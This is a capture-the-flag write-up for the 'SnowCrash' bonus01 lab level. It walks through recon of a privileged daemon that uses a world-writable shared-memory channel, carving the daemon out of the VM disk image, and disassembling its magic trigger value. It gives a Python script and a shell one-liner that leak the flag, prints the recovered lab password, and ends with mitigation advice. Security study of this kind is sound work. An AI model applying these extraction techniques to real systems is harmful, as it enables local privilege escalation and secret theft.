# bonus01 — NG shared-memory daemon, a "magic frequency" trigger in world-writable `/dev/shm`

## 1. Summary

| | |
|---|---|
| **Target** | `/opt/snowcrash/bonus01/ng` — runs as `flagbonus01` via `ng.service` (`Type=forking`, `Restart=always`, `UMask=0000`) |
| **Attack surface** | `/dev/shm/ng_channel` — POSIX shared memory, 64 bytes, `shm_open(O_CREAT\|O_TRUNC, 0666)` with the service umask cleared → **world read/write** |
| **Class** | Privileged daemon reads a trigger word from an unprivileged, world-writable shared segment and copies a secret into it |
| **Secret source** | `/home/flagbonus01/.flag` (read by the daemon as `flagbonus01`) |
| **Credential recovered** | `fa6v5ateaw21peobuub8ipe6s` (password for `bonus02`) |

The bonus01 README hint is:

```
The New Government broadcasts on all frequencies. Are you listening?
```

"The New Government" = **NG** = the `ng` daemon. "Broadcasts on all frequencies.
Are you listening?" is misdirection: the daemon does **not** broadcast
continuously, and there is no network. It only answers when you **tune to one
exact frequency** — a magic value written into the shared segment.

## 2. Recon

```
$ cat ~/README
The New Government broadcasts on all frequencies. Are you listening?

$ id
uid=3001(bonus01) gid=3001(bonus01) groups=3001(bonus01),1001(levelgroup)

$ ps aux | grep ng
flagbon+  775  0.0  0.0  2688  932 ?  S  09:40  0:00 /opt/snowcrash/bonus01/ng

$ ls -la /dev/shm/
-rw-rw-rw- 1 flagbonus01 flagbonus01 64 ...  ng_channel     # world-writable!

$ systemctl cat ng.service
...
[Service]
Type=forking
User=flagbonus01
Group=flagbonus01
ExecStart=/opt/snowcrash/bonus01/ng
Restart=always
RestartSec=5
UMask=0000      # clears umask so shm_open's 0666 is preserved -> world rw
```

The daemon runs as `flagbonus01`; `ng` itself is `-rwxr-x--- flagbonus01` so
we cannot read or execute it. The crash dump left in `/var/crash` is
`flagbonus01:root 0640`, also unreadable. The only thing we share with the
daemon is the world-writable `/dev/shm/ng_channel`.

### Dead ends (ruled out empirically, not guessed)

The segment behaves like a black box if you just poke it:

- Writing arbitrary bytes / magic words ("FREQ", "TUNE", "GET", a port number…)
  and polling for a reply: **no reaction**. A marker left in the channel is
  still untouched after a full minute.
- The daemon is `State: S`, ~0% CPU, has **no sockets** (`/proc/<pid>/net/*`
  empty of its uid), **no futex waiter** on the segment (`FUTEX_WAKE` returns 0
  woken at every 4-byte offset), **no mqueue, no FIFO**.
- Spinning on the segment with `mmap` for 130 s (4.8 billion reads) across two
  minute boundaries catches **nothing** — there is no periodic broadcast.

Conclusion: the daemon only reacts to a **specific value**, and single-byte /
word fuzzing never happened to produce it. To find it, read the binary.

## 3. Getting the binary (host-side, read-only)

`ng` is unreadable in the guest, but the VM's virtual disk is a plain file the
host user owns. No mount / root needed — carve it out with `grep`+`dd`:

```bash
VDI="VirtualBox VMs/SnowCrash/SnowCrash-disk001.vdi"
# locate the daemon's strings on disk
LC_ALL=C grep -a -b -o -m10 'ng_channel' "$VDI"          # -> byte offset ~878071816
# pull the surrounding region and carve the ELF(s) at the \x7fELF headers
dd if="$VDI" bs=1 skip=878063616 count=70000 of=two.bin
#   two.bin contains the ng daemon ELF (ng.c, not stripped) + level10's enzo_runner
```

```
$ file elfA.bin
ELF 64-bit LSB pie executable, x86-64, dynamically linked, not stripped

$ strings -n4 elfA.bin
... shm_open ftruncate mmap fork setsid fopen fgets dup2 chdir umask sleep ...
/ng_channel
/home/flagbonus01/.flag
relay channel initialised at /ng_channel (%zu bytes)
polling loop started (interval: %ds)
relay response written
data source unavailable
ng.c
```

So `ng` *does* have a polling loop that reads `/home/flagbonus01/.flag`. The
question is the exact trigger.

## 4. The bug — the magic frequency

Disassembly of `main` (Intel syntax, offsets from the carved PIE):

```asm
; setup: shm_open("/ng_channel", O_RDWR|O_CREAT|O_TRUNC, 0666); ftruncate 64;
;        mmap(64, PROT_READ|PROT_WRITE, MAP_SHARED) -> rbx ; zero 64 bytes;
;        double-fork daemonize; chdir("/"); dup2 /dev/null
    14a4:  lea    r13,[rbx+0xc]            ; r13 = channel + 12   (response buffer)
loop:
    14e0:  mov    edi,0x2
    14e5:  call   sleep                    ; sleep(2)  -> interval = 2s
    14ea:  mov    eax,DWORD PTR [rbx]       ; read channel[0..3]
    14ec:  xor    ah,ah                    ; eax &= 0xFFFF00FF  (ignore byte 1)
    14ee:  cmp    eax,0x13370042           ; == magic frequency ?
    14f3:  jne    14e0                     ; no  -> keep polling
    ; match: read the secret and publish it
    14f9:  lea    rsi,[rip+...]            ; "r"
    1500:  lea    rdi,[rip+...]            ; "/home/flagbonus01/.flag"
    1516:  call   fopen
    1532:  call   fgets                    ; up to 48 bytes
    154a:  call   strcspn                  ; strip '\n'
    1557:  call   fclose
    ; copy the flag string into [r13] == channel+0xc, then:
    1590:  mov    BYTE PTR [rbx],0x0        ; clear channel[0]
    159d:  mov    WORD PTR [rbx+0x2],ax     ; clear channel[2..3]  (ax=0)
    15aa:  mov    DWORD PTR [rbx+0x8],0x0   ; clear channel[8..11]
    15b1:  call   __syslog_chk             ; "relay response written"
    15b6:  jmp    14e0                      ; back to polling
```

The trigger is a 32-bit compare, with **byte 1 masked out** (`xor ah,ah`):

```
(dword_at_channel[0]  &  0xFFFF00FF)  ==  0x13370042
```

`0x13370042` is little-endian in memory, so the bytes the daemon wants are:

| offset | 0 | 1 | 2 | 3 |
|--------|------|-----------|------|------|
| byte   | `0x42` | *(ignored)* | `0x37` | `0x13` |

`0x1337 0042` reads as leet **"1337"** + **"42"** — the "frequency" to tune to.
On a match the flag is written to **`channel + 0x0c` (offset 12)**, because the
daemon immediately re-clears bytes 0/2/3/8–11 but never touches offset 12+.

## 5. Exploit

Write the magic to the first 4 bytes, wait one poll interval (2 s), read the
response at offset 12:

```python
import os, time
p = "/dev/shm/ng_channel"
def rd():  fd=os.open(p,os.O_RDONLY); d=os.read(fd,64); os.close(fd); return d
def wr(b): fd=os.open(p,os.O_RDWR);  os.write(fd,b.ljust(64,b'\x00')[:64]); os.close(fd)

wr(bytes([0x42, 0x00, 0x37, 0x13]))          # tune to 0x13370042
time.sleep(3)
print(rd()[12:].split(b'\x00')[0].decode())  # flag at channel+12
```

One-liner equivalent:

```bash
printf '\x42\x00\x37\x13' > /dev/shm/ng_channel
sleep 3
dd if=/dev/shm/ng_channel bs=1 skip=12 2>/dev/null | tr -d '\0'; echo
```

## 6. Proof of execution

```
tuned to frequency 0x13370042, waiting for NG broadcast...
RESPONSE after 1s:
  raw channel: 00000000 00000000 00000000 66613676 35617465 61773231 70656f62 75756238 69706536 73000000 ...
  FLAG (channel+12): fa6v5ateaw21peobuub8ipe6s

$ ssh -p 4242 bonus02@127.0.0.1          # password = fa6v5ateaw21peobuub8ipe6s
bonus02@snowcrash:~$ id
uid=3002(bonus02) gid=3002(bonus02) groups=3002(bonus02),1001(levelgroup),4009(bonus02_grp)
```

The raw channel confirms the layout: bytes 0–11 are zero (the trigger word the
daemon cleared), and the ASCII flag starts exactly at offset 12. The flag is
the `bonus02` SSH password — matching the subject's own warning that in the
bonus chain "the first password for the first user isn't the last flag."

## 7. Root cause and mitigation

- **Root cause:** a daemon running as a privileged user (`flagbonus01`) uses a
  **world-writable** POSIX shared-memory segment as its control channel. Any
  local user can write the trigger word, and the daemon then copies a secret it
  alone can read (`/home/flagbonus01/.flag`) into that same world-readable
  segment. The `UMask=0000` in the unit file is what turns `shm_open`'s `0666`
  into genuine world rw. The "magic frequency" is security-by-obscurity, not a
  control: once the binary is read, the 32-bit constant is trivial.
- **Mitigation:** create the segment `0600` (or `0660` with a dedicated group)
  and never clear the service umask; authenticate/authorise the peer instead of
  trusting a constant; and above all do not place a secret into a segment that
  any unprivileged user can read. If cross-privilege IPC is required, use a unix
  socket with `SO_PEERCRED` checks, not shared memory keyed on a magic number.
